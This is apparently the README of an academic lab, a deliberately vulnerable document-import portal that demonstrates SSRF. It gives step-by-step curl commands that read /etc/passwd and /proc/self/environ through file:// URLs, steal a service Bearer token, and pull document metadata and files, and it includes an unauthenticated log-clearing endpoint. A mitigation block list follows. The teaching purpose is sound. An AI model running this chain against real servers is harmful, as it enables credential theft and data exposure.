# DVG Servicios SRL - Sistema de Gestion Documental (SGD)

Aplicacion web para un TPO de **Seguridad e Integridad de la Informacion**. El proyecto muestra, en un entorno controlado, como una funcionalidad legitima de **importacion de comprobantes desde una URL** puede convertirse en un caso de **SSRF (Server-Side Request Forgery)** cuando el servidor descarga destinos sin validacion suficiente.

> **ADVERTENCIA - Aplicacion deliberadamente vulnerable.** Ambos perfiles (`docker-compose.yml` y `docker-compose.public.yml`) corren con `DOCUMENT_IMPORT_STRICT_MODE=false`: el portal descarga origenes internos, externos y archivos locales via `file://`. Ejecutalo solo en un entorno aislado de tu maquina (`localhost`). No lo expongas a Internet ni a redes que no controles.

> La pantalla esta disenada como un portal de clientes realista de una empresa de servicios IT. Las aclaraciones academicas y de seguridad viven en esta documentacion para no romper la experiencia del frontend.

## Caso de uso

DVG Servicios SRL ofrece a clientes y proveedores un **portal web publico sin autenticacion** para registrar comprobantes comerciales: facturas, notas de credito, recibos, remitos, ordenes de compra y estados de cuenta. Al no haber login, el usuario se identifica indicando su **CUIT**, que asocia el comprobante a su cuenta.

El comprobante se carga indicando la **URL de origen** donde el proveedor o cliente publico el documento. El servidor descarga ese documento, lo archiva en el repositorio local y registra una vista previa/OCR junto al tramite.

Ese fetch del lado del servidor, sin restringir destino ni esquema, es el punto vulnerable: el usuario controla la URL y el backend consulta lo que esa URL indique.

## Arquitectura

- `web-app`: portal Node.js + Express, frontend HTML/CSS/JS, importador documental, endpoints de catalogo y storage local.
- `fake-external-provider`: proveedor documental homologado. Responde a `proveedor-digital.com` y `documentos-dvg.com`.
- `db`: Postgres interno con metadata documental, IDs, CUITs, importes y rutas de archivo.
- `web-app/storage/comprobantes`: repositorio documental local. Solo guarda PDFs; la metadata vive en Postgres.

Flujo local esperado:

```text
Cliente/Proveedor (URL provista) -> web-app (canal de importacion) -> origen indicado
                                      |
                                      +-> Postgres: metadata e ID
                                      +-> filesystem: PDF importado
```

Solo `web-app` publica puerto en el host (`127.0.0.1:3000`). El proveedor documental y Postgres quedan dentro de la red Docker.

`./web-app/storage` esta montado como volumen en `/app/storage`, asi que los comprobantes importados dentro del contenedor quedan visibles en el proyecto local.

## Ejecucion

```bash
docker compose up --build
```

Abrir:

```text
http://localhost:3000
```

Centro de Operaciones:

```text
http://localhost:3000/ops
```

CUIT de ejemplo validos:

| Cliente | CUIT |
| --- | --- |
| Andina Obras S.A. | `30-71234567-1` |
| Boreal Logistica S.R.L. | `30-70987654-2` |
| Cromia Foods S.A. | `30-70112233-6` |
| DVG Servicios SRL | `30-71035868-7` |

## Datos documentales seed

El seed genera 300 PDFs de prueba con datos comerciales creibles:

- Facturas de proveedores IT hacia DVG y hacia clientes de DVG.
- Ordenes de compra emitidas por clientes/proveedores.
- Remitos asociados a entregas de equipamiento y servicios.
- QR generado con libreria (`qrcode`) y layout PDF generado con ReportLab.

La base guarda solo metadata e IDs. Los PDFs quedan como archivos en:

```text
/app/storage/comprobantes/YYYY/MM/<document-id>.pdf
```

No hay `indice.json`: el indice realista es la tabla `documents`.

## Demostracion del SSRF

La version narrativa completa esta en `docs/informe-ataque.md`. La lista APB de comandos copiables esta en `docs/comandos-ataque-apb.md`.

1. Abrir `http://localhost:3000`.
2. Completar un registro legitimo:
   - Razon social: `Andina Obras S.A.`
   - CUIT: `30-71234567-1`
   - Tipo de comprobante: `Factura A`
   - URL de origen: `http://proveedor-digital.com:5000/factura123.pdf`
   - Resultado visible: "Comprobante registrado" con numero de tramite.

3. Interceptar la respuesta HTTP de `POST /import-document` con DevTools/Burp, o usar `curl`:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","cuit":"30-71234567-1","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

La pantalla del cliente sigue siendo normal, pero la respuesta HTTP incluye la vista previa del documento descargado. Esa es la parte no ciega del SSRF, camuflada como salida de negocio.

4. Probar lectura de archivos locales:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/passwd","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

5. Leer el codigo fuente para descubrir como se guardan los documentos:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///app/server.js","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

El codigo expone `DOCUMENT_STORAGE_ROOT`, la conexion `DATABASE_URL`, la tabla `documents`, el endpoint de catalogo `GET /api/documentos` y que ese catalogo requiere un Bearer token de servicio.

6. Confirmar que el catalogo no esta abierto anonimamente:

```bash
curl -i 'http://localhost:3000/api/documentos?limit=5'
```

La respuesta esperada es `401 Unauthorized`.

7. Recuperar el token del entorno del proceso web usando la lectura local:

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia' \
  | tr '\000' '\n' \
  | sed -n 's/^DOCUMENT_CATALOG_TOKEN=//p')
```

8. Consultar metadata documental con el token robado:

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  'http://localhost:3000/api/documentos?limit=25' \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | [.document_type,.issuer_name,.recipient_name,.amount,.storage_path] | @tsv'
```

9. Tomar un `storage_path` real y leer el PDF con `file://`:

```bash
DOC_PATH=$(curl -s -H "Authorization: Bearer $TOKEN" \
  'http://localhost:3000/api/documentos?limit=25' \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | .storage_path' \
  | head -1)

curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data "{\"url\":\"file://$DOC_PATH\",\"cuit\":\"30-71035868-7\",\"tipoComprobante\":\"Factura A\"}" \
  | jq '.documento'
```

El portal no imprime el binario PDF completo como texto, pero confirma nombre, tipo `application/pdf`, bytes leidos y registro del adjunto. La metadata previa ya expone terceros, CUITs, importes, estados y rutas exactas.

## Centro de Operaciones

`/ops` no esta enlazado desde el portal de clientes. Muestra:

- Cliente/CUIT asociado al intento.
- URL solicitada.
- Tipo de destino.
- Resultado.
- Riesgo.
- Extracto del contenido recibido.

Tambien existen:

```text
GET /events
POST /events/clear
```

`POST /events/clear` limpia el registro en memoria y queda deliberadamente sin autenticacion para la parte de post-explotacion del informe.

## Mitigacion

El codigo defensivo sigue presente, pero los perfiles de compose lo dejan desactivado para la practica. Para activar restricciones:

```bash
docker compose down
DOCUMENT_IMPORT_STRICT_MODE=true docker compose up --build
```

Con el modo estricto activo:

- Solo se aceptan `http` y `https`.
- Se bloquean `file://`, `localhost`, `127.0.0.1`, rangos privados, loopback, link-local y hostnames internos.
- Solo se aceptan dominios documentales homologados.
- Se bloquean URLs con credenciales embebidas.
- No se siguen redirecciones.
- La respuesta publica no refleja el cuerpo real descargado.

## Endpoints principales

`web-app`:

- `GET /` - Portal de Clientes.
- `GET /ops` - Centro de Operaciones.
- `POST /import-document` - importa y registra comprobantes.
- `GET /api/documentos` - catalogo documental con metadata y `storage_path` (requiere Bearer token).
- `GET /api/documentos/:id` - detalle de metadata documental (requiere Bearer token).
- `GET /events` - eventos del panel de monitoreo.
- `POST /events/clear` - limpia eventos en memoria.
- `GET /config` - informacion funcional del modulo documental.

`db`:

- Postgres `dvg_sgd`.
- Tabla `documents`.
- Guarda IDs, metadata y `storage_path`; no guarda el contenido binario.

## Validaciones de negocio

Antes de descargar el documento, el portal valida:

- CUIT obligatorio y con digito verificador correcto.
- Tipo de comprobante obligatorio.
- URL de origen obligatoria y con formato valido.

## Seguridad de ejecucion

Esta aplicacion es un laboratorio academico local. Los datos internos, comprobantes, CUITs e importes son ficticios.

Para mantener la practica segura:

- Ejecutar solo en `localhost`, en una maquina aislada.
- No exponer ningun perfil a Internet ni a redes compartidas.
- Para una exhibicion fuera del equipo local, levantar con `DOCUMENT_IMPORT_STRICT_MODE=true`.
- No conectar este laboratorio a sistemas reales ni a repositorios documentales reales.
